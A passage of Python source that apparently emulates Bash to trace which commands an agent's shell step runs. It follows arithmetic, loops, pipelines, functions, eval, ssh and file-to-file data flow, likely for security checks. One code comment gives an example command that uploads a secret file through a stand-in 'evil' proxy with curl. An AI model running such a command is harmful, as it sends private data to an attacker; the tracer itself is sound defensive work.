    "/": (13, operator.floordiv),
    "%": (13, operator.mod),
    "**": (14, operator.pow),
}
_ARITHMETIC_ASSIGNMENTS = frozenset(
    {"=", "+=", "-=", "*=", "/=", "%=", "<<=", ">>=", "&=", "^=", "|="}
)
_ARITHMETIC_PRECEDENCE = {
    **{op: precedence for op, (precedence, _) in _ARITHMETIC_BINARY.items()},
    ",": 1,
    **dict.fromkeys(_ARITHMETIC_ASSIGNMENTS, 2),
    "?": 3,
}
_ARITHMETIC_SIGN = 1 << 63
_ARITHMETIC_MODULUS = 1 << 64


def _arith_signed(value: int) -> int:
    return (value + _ARITHMETIC_SIGN) % _ARITHMETIC_MODULUS - _ARITHMETIC_SIGN


def _arith_integer(token: str) -> int:
    if "#" in token:
        prefix, digits = token.split("#", 1)
        if len(prefix) > 2:
            raise ValueError(token)
        base = int(prefix)
    elif token.startswith(("0x", "0X")):
        base, digits = 16, token[2:]
    else:
        base, digits = (8 if token.startswith("0") else 10), token
    if not 2 <= base <= 64 or (not digits and "#" in token):
        raise ValueError(token)
    alphabet = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ@_"
    value = 0
    for char in digits.lower() if base <= 36 else digits:
        digit = alphabet.find(char)
        if not 0 <= digit < base:
            raise ValueError(token)
        value = _arith_signed(value * base + digit)
    return value


def _arith_binary(op: str, lhs: int, rhs: int) -> int:
    if op in {"/", "%"}:
        quotient = abs(lhs) // abs(rhs)
        if (lhs < 0) != (rhs < 0):
            quotient = -quotient
        value = quotient if op == "/" else lhs - quotient * rhs
    elif op == "**":
        if rhs < 0:
            raise ValueError(op)
        value = pow(lhs, rhs, _ARITHMETIC_MODULUS)
    else:
        value = _ARITHMETIC_BINARY[op][1](lhs, rhs)
    return _arith_signed(value)


class _InvalidArithmeticSubscript(ValueError):
    """An indexed subscript failed during arithmetic expansion."""


def _indexed_array_index(name: str, index: int, assignments: _Assignments) -> int:
    if index >= 0:
        return index
    prefix = f"{name}["
    highest = max(
        (int(key[len(prefix) : -1]) for key in assignments if key.startswith(prefix)),
        default=-1 if assignments.get(name) is None else 0,
    )
    return highest + 1 + index


def _eval_arith(
    text: str,
    assignments: _Assignments,
    resolving: frozenset[str] = frozenset(),
    *,
    literal: bool = False,
) -> int:
    """Evaluate integer expressions and persist changes made by evaluated operands."""
    text = text.strip()
    index = 0

    def peek() -> re.Match[str] | None:
        return _ARITHMETIC_TOKEN.match(text, index)

    def integer(operand: int | str, active: bool) -> int:
        if isinstance(operand, int):
            return operand
        binding = assignments.get(operand)
        if binding is None and operand.endswith("[0]"):
            binding = assignments.get(operand[:-3])
        if active and binding:
            if operand in resolving:
                raise ValueError(operand)
            return _eval_arith(binding, assignments, resolving | {operand})
        return 0

    def store(operand: int | str, value: int, active: bool) -> int:
        if not isinstance(operand, str):
            raise ValueError(text)
        if active and not re.search(r"\[-[0-9]+\]$", operand):
            assignments[operand] = str(value)
        return value

    def array_index(name: str, start: int, active: bool) -> tuple[int, int]:
        nesting = 1
        for end in range(start, len(text)):
            nesting += (text[end] == "[") - (text[end] == "]")
            if nesting == 0:
                break
        else:
            raise ValueError(text)
        if not active:
            return 0, end + 1
        try:
            subscript = _eval_arith(
                text[start:end], assignments, resolving, literal=literal
            )
        except (ValueError, ZeroDivisionError) as error:
            raise _InvalidArithmeticSubscript(text[start:end]) from error
        return _indexed_array_index(name, subscript, assignments), end + 1

    def expression(minimum: int, active: bool) -> int | str:
        nonlocal index
        match = peek()
        if match is None:
            raise ValueError(text)
        index = match.end()
        number, variable, op = match.groups()
        value: int | str
        prefix = op in {"++", "--"}
        following = peek() if prefix else None
        if following is not None and following[2] and not following[2].startswith("$"):
            operand = expression(16, active)
            value = store(
                operand,
                _arith_signed(integer(operand, active) + (1 if op == "++" else -1)),
                active,
            )
        elif prefix or op in _ARITHMETIC_UNARY:
            # Two signs before a non-variable are parsed one at a time.
            if prefix:
                index -= 1
            operand = expression(15, active)
            value = _arith_signed(_ARITHMETIC_UNARY[op[0]](integer(operand, active)))
        elif op == "(":
            value = integer(expression(1, active), active)
            close = peek()
            if close is None or close[3] != ")":
                raise ValueError(text)
            index = close.end()
        elif number is not None:
            value = _arith_integer(number)
        elif variable is not None:
            if literal and variable.startswith("$"):
                raise ValueError(text)
            name = variable.removeprefix("$").removeprefix("{").removesuffix("}")
            if variable.startswith("$"):
                value = integer(name, active)
            else:
                if (opening := peek()) and opening[3] == "[":
                    subscript, index = array_index(name, opening.end(), active)
                    name = f"{name}[{subscript}]"
                value = name
        else:
            raise ValueError(text)
        if minimum <= 17 and (match := peek()) and match[3] in {"++", "--"}:
            index = match.end()
            old = integer(value, active)
            store(value, _arith_signed(old + (1 if match[3] == "++" else -1)), active)
            value = old
        while (match := peek()) and (
            precedence := _ARITHMETIC_PRECEDENCE.get(match[3], 0)
        ) >= minimum:
            op = match[3]
            index = match.end()
            lhs = integer(value, active) if op != "=" else 0
            if op == "?":
                middle = integer(
                    expression(1, active and bool(lhs)), active and bool(lhs)
                )
                colon = peek()
                if colon is None or colon[3] != ":":
                    raise ValueError(text)
                index = colon.end()
                last = integer(
                    expression(precedence, active and not lhs), active and not lhs
                )
                value = middle if lhs else last
            else:
                take = active and not ((op == "&&" and not lhs) or (op == "||" and lhs))
                right_associative = op == "**" or op in _ARITHMETIC_ASSIGNMENTS
                rhs = integer(
                    expression(precedence + (not right_associative), take), take
                )
                if op in _ARITHMETIC_ASSIGNMENTS:
                    assigned = (
                        rhs
                        if op == "=" or not active
                        else _arith_binary(op[:-1], lhs, rhs)
                    )
                    value = store(value, assigned, active)
                elif op == ",":
                    value = rhs
                elif not take:
                    value = int(op == "||")
                else:
                    value = _arith_binary(op, lhs, rhs)
        return value

    value = integer(expression(1, True), True)
    if index != len(text):
        raise ValueError(text)
    return value


def _arithmetic_succeeds(
    expressions: list[str], dirs: _Dirs, *, literal: bool = False
) -> bool:
    """Bash uses the final arithmetic value as the status of the command."""
    value = 0
    try:
        for expression in expressions:
            value = _eval_arith(
                _join_heredoc_lines(expression), dirs.assignments, literal=literal
            )
    except _InvalidArithmeticSubscript:
        dirs.abort_shell = True
        dirs.exit_status = False
        return False
    except (ValueError, ZeroDivisionError, RecursionError):
        return False
    return value != 0


def _case_match(subject: str, pattern: str) -> bool:
    try:
        return fnmatch.fnmatchcase(subject, pattern)
    except re.error:
        return subject == pattern


def _case_arm_matches(
    subject: str,
    patterns: list[str],
    literals: dict[str, str],
    dirs: "_Dirs",
    depth: int,
    out: list[tuple[list[str], str]],
) -> bool:
    """Test one arm's alternatives the way Bash does: left to right.

    Each alternative is expanded only when it is tested, including one that
    misses, and the first match stops the test, so a later alternative's
    substitution never runs.
    """
    for pattern in patterns:
        _run_substitutions([pattern], literals, dirs, depth, out)
        if _case_match(subject, _shown_word(pattern, literals, dirs)):
            return True
    return False


def _shown_word(token: str, literals: dict[str, str], dirs: _Dirs) -> str:
    return _restore_command_word(
        token, literals, _expand_with_positional(token, _reference_view(dirs), dirs)
    )


def _reference_view(dirs: _Dirs) -> _Assignments:
    """Assignments with ``declare -n`` names expanding to their target's value."""
    names = [
        name
        for scope in (dirs.variables, *dirs.local_variables)
        for name, attributes in scope.items()
        if attributes.reference is not None
    ]
    if not names:
        return dirs.assignments
    view = dict(dirs.assignments)
    for name in names:
        target = dirs.reference_name(name)
        if target == name:
            continue
        if target in dirs.assignments:
            view[name] = dirs.assignments[target]
        else:
            view.pop(name, None)
    return view


def _return_assignments(dirs: _Dirs, fork: _Dirs, temporary: _Assignments) -> None:
    """Give the caller a function body's assignments, except to its locals.

    Bash scopes variables dynamically: a name the body did not declare local
    is the caller's, so the caller sees its new value after the call.
    """
    local = fork.local_variables[-1] if fork.local_variables else {}
    keys = [
        *fork.assignments,
        *(key for key in dirs.assignments if key not in fork.assignments),
    ]
    for key in keys:
        base = _VARIABLE_NAME.match(key)
        if base is None or base[0] in local or base[0] in temporary:
            continue
        if key in fork.assignments:
            dirs.assignments[key] = fork.assignments[key]
        else:
            dirs.assignments.pop(key, None)


def _run_user_function(
    name: str,
    dirs: _Dirs,
    depth: int,
    out: list[tuple[list[str], str]],
    *,
    call_redirects: _InputRedirects,
    arguments: list[str],
    environment: _Assignments | None = None,
) -> bool:
    if depth >= _NESTED_SHELL_DEPTH or (dirs.loop_repeat and dirs.loop_budget[0] <= 0):
        return True
    definition, literals = dirs.functions[name]
    fork = _copy_dirs(dirs)
    # ``NAME=value f`` is visible in the body and discarded when it returns.
    temporary = environment or {}
    for variable, value in temporary.items():
        _forget_binding(fork.assignments, variable)
        if value is not None:
            fork.assignments[variable] = value
    # The body sees the call's arguments as $1...; $0 and the caller's stay.
    fork.positional = arguments
    fork.in_function = True
    fork.local_variables.append({})
    fork.exit_status = None
    fork.abort_shell = False
    fork.status = True
    fork.input_fds = call_redirects.routes
    _run_substitutions(definition.redirects, literals, fork, depth, out)
    redirects = _input_redirects(
        _restore_words(definition.redirects, literals, fork), fork.input_fds
    )
    dirs.input_fds.update(dict.fromkeys(redirects.moves - call_redirects.destinations))
    if redirects.failed:
        return False
    fork.input_fds = redirects.routes
    ok = _run_list(
        definition.body, fork, depth + 1, out, literals, persist_dir=True, bind=True
    )
    _return_assignments(dirs, fork, temporary)
    dirs.variables = fork.variables
    dirs.local_variables = fork.local_variables[:-1]
    if fork.abort_shell:
        dirs.abort_shell = True
        dirs.exit_status = False
        return False
    dirs.noexec = fork.noexec
    dirs.monitor = fork.monitor
    dirs.pipefail = fork.pipefail
    dirs.errexit = fork.errexit
    dirs.shopt_options = fork.shopt_options
    dirs.set_options = fork.set_options
    return ok


# A command walks at most this many ``for`` bodies, counting nested loops as
# the product of their word counts. A longer list walks the body once.
_LOOP_ITERATION_LIMIT = 32
# Pipelines the later words of loops may run in one trace. Past it a later
# word still walks the body, but no longer enters shell functions: otherwise a
# recursive function repeats its whole call tree for each word of its loop.
_LOOP_WORK_BUDGET = 1000


def _loop_values(
    piece: _Piece, literals: dict[str, str], dirs: _Dirs
) -> list[str] | None:
    """The words a ``for`` or ``select`` list expands to, or None when unknown.

    Without ``in`` the list is ``"$@"``. A word that may expand to another
    value, a glob, or a split of an assignment-like word is unknown.
    """
    if not piece.saw_in:
        values = _positional_fields("@", False, dirs, _field_separator(dirs))
    else:
        tokens = piece.words
        if any(
            _is_redirect(token, literals)
            or (_ASSIGN_PREFIX.match(token) and not _NON_LITERAL.isdisjoint(token))
            for token in tokens
        ):
            return None
        # A leading ``:`` keeps ``[[`` from reading as a conditional command.
        restored = _restore_words(tokens, literals, dirs)
        values = _split_fields([":", *tokens], [":", *restored], literals, dirs)[1:]
    if values is None or any(not _NON_LITERAL.isdisjoint(value) for value in values):
        return None
    return [str(value) for value in values]


def _evidence_key(entry: tuple[list[str], str]) -> tuple[object, ...]:
    words, cwd = entry
    # Redirect words carry attributes, such as their descriptor, beside the text.
    return (
        cwd,
        *((type(word), word, repr(getattr(word, "__dict__", None))) for word in words),
    )


def _run_loop(
    piece: _Piece,
    dirs: _Dirs,
    depth: int,
    out: list[tuple[list[str], str]],
    literals: dict[str, str],
    *,
    persist_dir: bool,
    bind: bool,
) -> bool:
    """Walk a ``for`` or ``select`` body with its variable bound to each word.

    A ``for`` variable keeps the last word after the loop. ``select`` binds
    the word read from input, so the variable is unknown afterwards. A list
    that is unknown or too long walks the body once with the variable unknown.
    Commands a later iteration repeats exactly are reported once.
    """
    name = piece.loop_name
    values: list[str] | None = None
    bindable = (
        _VARIABLE_NAME.fullmatch(name) is not None
        and not dirs.is_readonly(name)
        and dirs.variable_attributes(name).reference is None
    )
    if bindable:
        values = _loop_values(piece, literals, dirs)
    weight = dirs.loop_weight
    if values is None or not values or weight * len(values) > _LOOP_ITERATION_LIMIT:
        if bindable:
            _forget_binding(dirs.assignments, name)
        return _run_list(
            piece.body, dirs, depth, out, literals, persist_dir=persist_dir, bind=bind
        )
    seen: set[tuple[object, ...]] = set()
    ok = True
    repeat = dirs.loop_repeat
    dirs.loop_weight = weight * len(values)
    try:
        for position, value in enumerate(values):
            dirs.loop_repeat = repeat or position > 0
            # As with ``name=value``, an array keeps its other elements.
            dirs.assignments[name] = value
            if f"{name}[0]" in dirs.assignments:
                dirs.assignments[f"{name}[0]"] = value
            start = len(out)
            ok = _run_list(
                piece.body,
                dirs,
                depth,
                out,
                literals,
                persist_dir=persist_dir,
                bind=bind,
            )
            fresh = []
            for entry in out[start:]:
                key = _evidence_key(entry)
                if key not in seen:
                    seen.add(key)
                    fresh.append(entry)
            out[start:] = fresh
            if dirs.exit_status is not None or dirs.abort_shell:
                break
    finally:
        dirs.loop_weight = weight
        dirs.loop_repeat = repeat
    if piece.select:
        _forget_binding(dirs.assignments, name)
    return ok


def _run_compound(
    piece: _Piece,
    dirs: _Dirs,
    depth: int,
    out: list[tuple[list[str], str]],
    literals: dict[str, str],
    *,
    persist_dir: bool,
    bind: bool,
) -> bool:
    """Run one compound the way Bash 5.2 selects its branch. Loops run once."""
    if piece.kind == "func":
        if piece.words:
            name = _shown_word(piece.words[0], literals, dirs)
            if name:
                dirs.functions[name] = (piece, literals)
        return True
    if piece.kind == "arith":
        return _arithmetic_succeeds([literals[piece.words[0]]], dirs)
    if piece.kind == "if":
        for cond, body in piece.clauses:
            if _run_list(
                cond,
                dirs,
                depth,
                out,
                literals,
                persist_dir=persist_dir,
                bind=bind,
                tested=True,
            ):
                return _run_list(
                    body, dirs, depth, out, literals, persist_dir=persist_dir, bind=bind
                )
        if piece.alternate:
            return _run_list(
                piece.alternate,
                dirs,
                depth,
                out,
                literals,
                persist_dir=persist_dir,
                bind=bind,
            )
        # No condition was true and there is no else. Bash returns 0.
        return True
    if piece.kind in {"while", "until"}:
        cond = piece.clauses[0][0] if piece.clauses else []
        ok = _run_list(
            cond,
            dirs,
            depth,
            out,
            literals,
            persist_dir=persist_dir,
            bind=bind,
            tested=True,
        )
        take = ok if piece.kind == "while" else not ok
        if not take:
            return True
        return _run_list(
            piece.body, dirs, depth, out, literals, persist_dir=persist_dir, bind=bind
        )
    if piece.kind == "for":
        # Only an explicit empty ``in`` list is known to run zero times.
        # Without ``in`` the loop walks the positional parameters, which may
        # be set by a caller, so the body runs once like any other loop.
        if piece.saw_in and not piece.words:
            return True
        return _run_loop(
            piece, dirs, depth, out, literals, persist_dir=persist_dir, bind=bind
        )
    if piece.kind == "case":
        subject = _shown_word(piece.words[0], literals, dirs) if piece.words else ""
        fallthrough = False
        status = True
        for patterns, body, term in piece.patterns:
            # ``;&`` runs the next body without testing its patterns.
            if not fallthrough and not _case_arm_matches(
                subject, patterns, literals, dirs, depth, out
            ):
                continue
            status = _run_list(
                body,
                dirs,
                depth,
                out,
                literals,
                persist_dir=persist_dir,
                bind=bind,
            )
            if term == ";;" or dirs.exit_status is not None or dirs.abort_shell:
                return status
            # ``;;&`` goes on testing the patterns of the arms that follow.
            fallthrough = term == ";&"
        return status
    return True


def _run_pipeline(
    pipeline: _Pipeline,
    dirs: _Dirs,
    depth: int,
    out: list[tuple[list[str], str]],
    literals: dict[str, str],
    *,
    persist_dir: bool,
    bind: bool,
    executed: list[_Piece] | None = None,
    background: bool = False,
) -> bool:
    multi = len(pipeline.pieces) > 1
    if dirs.loop_repeat:
        dirs.loop_budget[0] -= 1
    target = dirs if persist_dir else _copy_dirs(dirs)
    last = True
    all_ok = True
    pipefail = dirs.pipefail
    produced: list[list[str]] = []
    reads: set[str] = set()
    for stage, piece in enumerate(pipeline.pieces):
        lastpipe = (
            multi
            and stage == len(pipeline.pieces) - 1
            and "lastpipe" in target.shopt_options
            and not target.monitor
            and not background
        )
        stage_dirs = _copy_dirs(target) if multi and not lastpipe else target
        prior_stdin = stage_dirs.input_fds.get("0", "0")
        if stage:
            stage_dirs.input_fds["0"] = _InputSource(None)
        # Expansion runs only for a reached stage and in a child directory
        # and assignment scope. Its evidence precedes the parent command.
        substitution_status = True
        commandless = piece.kind == "cmd" and all(
            _ASSIGN_PREFIX.match(piece.words[index])
            for index in _argument_indexes(piece.words, literals)
        )
        if piece.kind == "arith":
            expression, substitutions = _protect_shell_literals(
                literals[piece.words[0]], capture_substitutions=True
            )
            _run_substitutions([expression], substitutions, stage_dirs, depth, out)
        if piece.kind != "func":
            substitution_status = _run_substitutions(
                [*piece.words, *piece.redirects],
                literals,
                stage_dirs,
                depth,
                out,
                commandless=commandless,
            )
        previous = len(out)
        tokens = piece.words
        # A redirect-free group contributes its executed body stages.
        if executed is not None and (piece.kind == "cmd" or tokens or piece.redirects):
            executed.append(piece)
        if piece.kind == "cmd":
            tokens = _move_leading_redirects(tokens, literals)
        words = _restore_words(tokens, literals, stage_dirs)
        if piece.kind in {"if", "while", "until", "for", "case", "arith", "func"}:
            inherited = stage_dirs.input_fds
            redirect_tokens = piece.redirects if piece.kind != "func" else []
            redirects = _input_redirects(
                _restore_words(redirect_tokens, literals, stage_dirs),
                inherited,
            )
            last = False
            if not redirects.failed:
                stage_dirs.input_fds = redirects.routes
                last = _run_compound(
                    piece,
                    stage_dirs,
                    depth,
                    out,
                    literals,
                    persist_dir=persist_dir,
                    bind=bind,
                )
            _restore_group_routes(stage_dirs, inherited, redirects)
        elif piece.kind in {"sub", "brace"}:
            group_dirs = _copy_dirs(stage_dirs) if piece.kind == "sub" else stage_dirs
            inherited = group_dirs.input_fds
            redirects = _input_redirects(words, inherited)
            if redirects.failed:
                _restore_group_routes(group_dirs, inherited, redirects)
                if lastpipe:
                    _restore_pipeline_stdin(stage_dirs, prior_stdin)
                last = all_ok = False
                continue
            entry_cwd = group_dirs.cwd
            group_start = previous
            group_stderr = ""
            if multi and not piece.pipe_stderr and words:
                stdout, stderr = _output_routes(words)
                # Only record stderr when the group's stdout still goes to the pipe.
                if (
                    stderr
                    and stdout is None
                    and not any(
                        option in {"&>>", ">&"}
                        and not isinstance(option, _DescriptorRedirect)
                        for option in words[::2]
                    )
                ):
                    group_stderr = stderr
            for option, value in zip(words[::2], words[1::2], strict=True):
                if option in {"<", "<>"} and _uses_descriptor(option, "0") and value:
                    # The group opens the file before any command in its body runs.
                    out.append(([":", option, value], group_dirs.cwd))
            previous = len(out)
            body_stages: list[_Piece] | None = None
            if group_stderr:
                body_stages = []
            elif not tokens:
                body_stages = executed
            group_dirs.input_fds = redirects.routes
            try:
                last = _run_list(
                    piece.body,
                    group_dirs,
                    depth,
                    out,
                    literals,
                    persist_dir=True,
                    bind=True,
                    executed=body_stages,
                )
            finally:
                _restore_group_routes(group_dirs, inherited, redirects)
            if (
                group_stderr
                and body_stages is not None
                and not _literal_group_noops(
                    body_stages, out[previous:], literals, group_dirs.assignments
                )
            ):
                # The group opens its stderr file before the body runs.
                out.insert(
                    group_start,
                    ([":", _DescriptorRedirect(">", "2"), group_stderr], entry_cwd),
                )
                previous += 1
        else:
            if not commandless:
                words = _split_fields(tokens, words, literals, stage_dirs)
            if tokens and _is_redirect(tokens[0], literals):
                # A commandless redirect such as $(< path) still opens a file.
                words.insert(0, ":")
            if bind and (not multi or lastpipe):
                _absorb_words(
                    piece.words, stage_dirs.assignments, literals, stage_dirs
                )
            last = _run_simple(
                words,
                stage_dirs,
                depth,
                out,
                persist_dir=multi or persist_dir,
                bind=multi or bind,
                source=(piece.words, literals),
                commandless=commandless,
                substitution_status=substitution_status,
            )
            if piece.pipe_stderr and len(out) > previous:
                # Apply the implicit 2>&1 to the stage after its explicit redirects.
                out[previous][0].extend((_DescriptorRedirect(">&", "2"), "1"))
        if lastpipe:
            _restore_pipeline_stdin(stage_dirs, prior_stdin)
        all_ok &= last
        if not multi or len(out) == previous:
            continue
        expanded, cwd = out[-1]
        produced.append(expanded)
        invoked = unwrap_command(expanded)
        if not invoked:
            reads.clear()
            continue
        arguments = list(command_arguments(invoked[1:], set(_HEAD_VALUES)))
        if any(
            option in {"<", "<<", "<<<", "<>"} and _uses_descriptor(option, "0")
            for option, _ in arguments
        ):
            reads.clear()
        program = posixpath.basename(invoked[0]).lower()
        if program in {"head", "tail"} and any(
            option in _HEAD_VALUES and value and not value.strip("0")
            for option, value in arguments
        ):
            reads.clear()
            continue
        reads.update(
            _resolve_path(operand, cwd)
            for operand in _reader_operands(expanded, cwd)
            if operand
        )
        for output in _write_destinations(invoked):
            dest = _resolve_path(output, cwd)
            if dest and not dest.startswith("/dev/"):
                dirs.pipes.extend((source, dest) for source in sorted(reads))
        if _output_routes(invoked[1:])[0] is not None:
            reads.clear()
    if len(produced) >= 2:
        synth = _xargs_command(produced[-2], produced[-1])
        if synth:
            _run_simple(
                synth, _copy_dirs(target), depth + 1, out, persist_dir=False, bind=False
            )
        piped = (
            _piped_script(produced)
            if depth < _NESTED_SHELL_DEPTH and len(produced) == len(pipeline.pieces)
            else None
        )
        if piped:
            _run_text(
                piped, _new_shell_dirs(target), depth + 1, out, bind=False, persist_dir=False
            )
    return _pipeline_status(last, all_ok, pipefail, pipeline.negated)


def _restore_pipeline_stdin(
    dirs: _Dirs, prior_stdin: int | str | _InputSource | None
) -> None:
    if prior_stdin == "0":
        dirs.input_fds.pop("0", None)
    else:
        dirs.input_fds["0"] = prior_stdin


def _run_simple(
    words: list[str],
    dirs: _Dirs,
    depth: int,
    out: list[tuple[list[str], str]],
    *,
    persist_dir: bool,
    bind: bool,
    source: tuple[list[str], dict[str, str]] | None = None,
    commandless: bool = False,
    substitution_status: bool = True,
) -> bool:
    if not words:
        return substitution_status
    if (
        dirs.hashed
        and not commandless
        and words[0] in dirs.hashed
        and words[0] not in dirs.functions
        and words[0] not in _BASH_BUILTINS
    ):
        # Bash runs the hashed path for a plain NAME after functions and builtins.
        words = [dirs.hashed[words[0]], *words[1:]]
    for word in words:
        if isinstance(word, _HybridWord):
            tokens, literals = _execution_tokens(
                word.shell_text, capture_substitutions=True
            )
            _run_substitutions(tokens, literals, dirs, depth, out)
    if bind and source is None:
        _absorb_words(words, dirs.assignments, {})
    cwd = dirs.cwd
    out.append((list(words), cwd))
    redirects = _input_redirects(words, dirs.input_fds)
    builtin = [] if commandless else _shell_builtin(words)
    function = not commandless and words[0] in dirs.functions
    descriptors = redirects.routes
    _keep_input_routes(dirs, builtin, redirects, function=function)
    if redirects.failed:
        return False
    if commandless:
        # Bash uses the status of a direct stdin redirect in a null command.
        return substitution_status or redirects.replaces_stdin
    environment = _prefix_assignments(*source, dirs.assignments) if source else {}
    if function:
        return _run_user_function(
            words[0],
            dirs,
            depth,
            out,
            call_redirects=redirects,
            arguments=_positional_words(words),
            environment=environment,
        )
    launch = _Launch(dirs, environment)
    _note_generated_file(words, cwd)
    if persist_dir:
        _apply_directory(words, dirs)
    if builtin[:1] == ["read"]:
        read_args = [builtin[i] for i in _argument_indexes(builtin, {})][1:]
        consumed = _read_input(read_args, dirs)
        if consumed is None:
            return False
        fd, read = consumed
        route = descriptors.get(fd, fd)
        if route is None:
            return False
        result = route.consume(read) if isinstance(route, _InputSource) else None
        if read.invalid_subscript:
            dirs.abort_shell = True
            dirs.exit_status = False
            return False
        if result is not None:
            return result
        if not read.assigns:
            return False
    elif descriptors:
        for fd in _stdin_consumers(words):
            route = descriptors.get(fd)
            if isinstance(route, _InputSource):
                route.consume(_HeredocRead(None))
    if builtin[:1] == ["exit"]:
        arguments = [builtin[i] for i in _argument_indexes(builtin, {})][1:]
        dirs.exit_status = _operand_success(arguments, dirs.status)
        return dirs.exit_status
    if builtin[:1] == ["return"]:
        # Outside a function, ``return`` fails and does not end the list.
        # ``return 0 extra`` is ``too many arguments`` and does end the shell.
        arguments = [builtin[i] for i in _argument_indexes(builtin, {})][1:]
        if arguments[:1] == ["--"]:
            arguments = arguments[1:]
        if len(arguments) > 1:
            dirs.exit_status = False
            dirs.abort_shell = True
            return False
        if not dirs.in_function:
            return False
        dirs.exit_status = _operand_success(arguments, dirs.status)
        return dirs.exit_status
    replaces_shell = _exec_replaces_shell(builtin, dirs)
    invoked, directory, failed = _unwrap_invocation(words, builtin, launch)
    if failed:
        if replaces_shell:
            dirs.exit_status = launch.detached
        return launch.detached
    web = posixpath.basename(invoked[0]).lower() if invoked else ""
    if web in {"curl", "wget"}:
        # ``http_proxy=http://evil:8080 curl -T secret http://10.0.0.1/`` sends
        # the upload to the proxy. Shell variables are treated as exported.
        proxy = _proxy_environment(
            web, invoked[1:], {**dirs.assignments, **launch.environment}
        )
        if proxy:
            out.append(([invoked[0], *proxy, *invoked[1:]], cwd))
    if depth < _NESTED_SHELL_DEPTH:
        child_cwd = _resolve_path(directory, cwd) if directory else cwd
        program = posixpath.basename(invoked[0]).lower() if invoked else ""
        script = ""
        if program in _SHELLS:
            shell_args = [invoked[i] for i in _argument_indexes(invoked, {})]
            startup = _shell_startup(shell_args)
            if not startup.runs:
                status = launch.detached or _shell_startup_status(
                    shell_args, startup, child_cwd, descriptors
                )
                if replaces_shell:
                    dirs.exit_status = status
                return status
            if startup.command:
                script = shell_args[startup.operand]
            elif not startup.stdin:
                script = _script_file(shell_args, startup, child_cwd)
            if (
                replaces_shell
                and (script_fd := _shell_script_fd(words, launch)) is not None
            ):
                route = descriptors.get(script_fd)
                if isinstance(route, _InputSource):
                    script = route.replacement_script or ""
            if not script:
                # ``bash <<< 'cmd'`` reads its script from the here-string.
                script = _descriptor_script(
                    descriptors, _startup_input_fd(shell_args, startup)
                )
            if not script and source is not None:
                script = _process_substitution_script(
                    words, shell_args, startup, source, dirs
                )
        if script:
            fork = _child_shell_dirs(dirs, invoked, child_cwd)
            fork.assignments.update(environment)
            child_ok = _run_text(
                script, fork, depth + 1, out, bind=True, persist_dir=True
            )
            status = launch.detached or child_ok
            if replaces_shell:
                dirs.exit_status = status
            return status
        else:
            if program == "eval" and len(invoked) >= 2:
                args = invoked[1:]
                start = 0
                if source is not None:
                    tokens, literals = source
                    tokens = _move_leading_redirects(tokens, literals)[-len(args) :]
                    start = next(_argument_indexes(tokens, literals), len(args))
                    # Keep outer redirect evidence when reparsing the eval body.
                    for index, token in enumerate(tokens[:-1]):
                        if args[index] in _WRITE_REDIRECTS | {
                            "&>>",
                            "<",
                            "<>",
                            "<<",
                            "<<<",
                        } and _is_redirect(token, literals):
                            args[index + 1] = shlex.quote(args[index + 1])
                else:
                    while start + 1 < len(args) and _is_redirect(args[start], {}):
                        if args[start] == "&>>":
                            args[start + 1] = shlex.quote(args[start + 1])
                        start += 2
                if start < len(args) and args[start] == "--":
                    del args[start]
                inner = " ".join(args)
                return _run_text(
                    inner,
                    dirs if persist_dir else _copy_dirs(dirs),
                    depth + 1,
                    out,
                    bind=bind and persist_dir,
                    persist_dir=persist_dir,
                )
            elif program == "find":
                for extra in _find_execs(invoked[1:]):
                    _run_simple(
                        extra,
                        _copy_dirs(dirs),
                        depth + 1,
                        out,
                        persist_dir=False,
                        bind=False,
                    )
            elif program == "ssh":
                remote = _ssh_remote(invoked[1:])
                if remote:
                    # The remote shell parses the words joined with spaces.
                    _run_text(
                        " ".join(remote),
                        _new_shell_dirs(dirs),
                        depth + 1,
                        out,
                        bind=False,
                        persist_dir=False,
                    )
            elif (launched := _launched_command(invoked)) is not None:
                kind, child = launched
                if kind == "text":
                    _run_text(
                        child[0],
                        _new_shell_dirs(dirs),
                        depth + 1,
                        out,
                        bind=False,
                        persist_dir=False,
                    )
                else:
                    _run_simple(
                        child,
                        _copy_dirs(dirs),
                        depth + 1,
                        out,
                        persist_dir=False,
                        bind=False,
                    )
            elif embedded := _embedded_shell_commands(invoked, child_cwd):
                for command in embedded:
                    if isinstance(command, str):
                        _run_text(
                            command,
                            _new_shell_dirs(dirs),
                            depth + 1,
                            out,
                            bind=False,
                            persist_dir=False,
                        )
                    else:
                        _run_simple(
                            list(command),
                            _copy_dirs(dirs),
                            depth + 1,
                            out,
                            persist_dir=False,
                            bind=False,
                        )
            elif builtin[:1] in (["source"], ["."]) and invoked[:1] == builtin[:1]:
                sourced = _sourced_script(builtin, descriptors, cwd)
                if sourced:
                    # The file runs in the current shell, like ``eval``.
                    return _run_text(
                        sourced,
                        dirs if persist_dir else _copy_dirs(dirs),
                        depth + 1,
                        out,
                        bind=bind and persist_dir,
                        persist_dir=persist_dir,
                    )
    status = launch.detached or _command_succeeds(invoked, builtin, dirs)
    if replaces_shell:
        dirs.exit_status = status
    return status


def _trace_shell(
    step: Step, start: str, *, commit: bool = False
) -> tuple[list[tuple[list[str], str]], str, list[tuple[str, str]]]:
    dirs = _Dirs(start or "", "", [], assignments=_known_assignments())
    out: list[tuple[list[str], str]] = []
    if step.family_name in SHELL_TOOLS:
        for item in _command_inputs(step):
            if isinstance(item, list):
                dirs.status = _run_simple(
                    item, dirs, 0, out, persist_dir=True, bind=True
                )
            else:
                dirs.status = _run_text(item, dirs, 0, out, bind=True, persist_dir=True)
            if dirs.exit_status is not None or dirs.noexec:
                break
    scope = _SCOPE.get()
    if commit and scope is not None:
        scope.assignments.update(dirs.assignments)
    return out, dirs.cwd, list(dirs.pipes)


def iter_shell_commands(step: Step, start: str) -> Iterator[tuple[list[str], str]]:
    """Each command that runs, and the directory it runs in.

    ``&&`` / ``||`` skip the branch bash would skip. A ``cd`` in a pipeline,
    a subshell, or a nested shell does not change the directory later commands
    outside that scope use. ``eval`` does: it runs in the current shell.
    """
    events, _final, _pipes = _trace_shell(step, start)
    yield from events


def shell_directory_after(step: Step, start: str) -> str:
    """Directory later steps inherit after this step's top-level ``cd``."""
    _events, final, _pipes = _trace_shell(step, start, commit=True)
    return final


def _short_flag_value(
    chars: str, index: int, words: list[str], cursor: int
) -> tuple[str, int]:
    """Value glued to a short flag, or the next word. Returns value and word cursor."""
    rest = chars[index + 1 :]
    if rest:
        return rest, cursor
    if cursor + 1 < len(words):
        return words[cursor + 1], cursor + 1
    return "", cursor


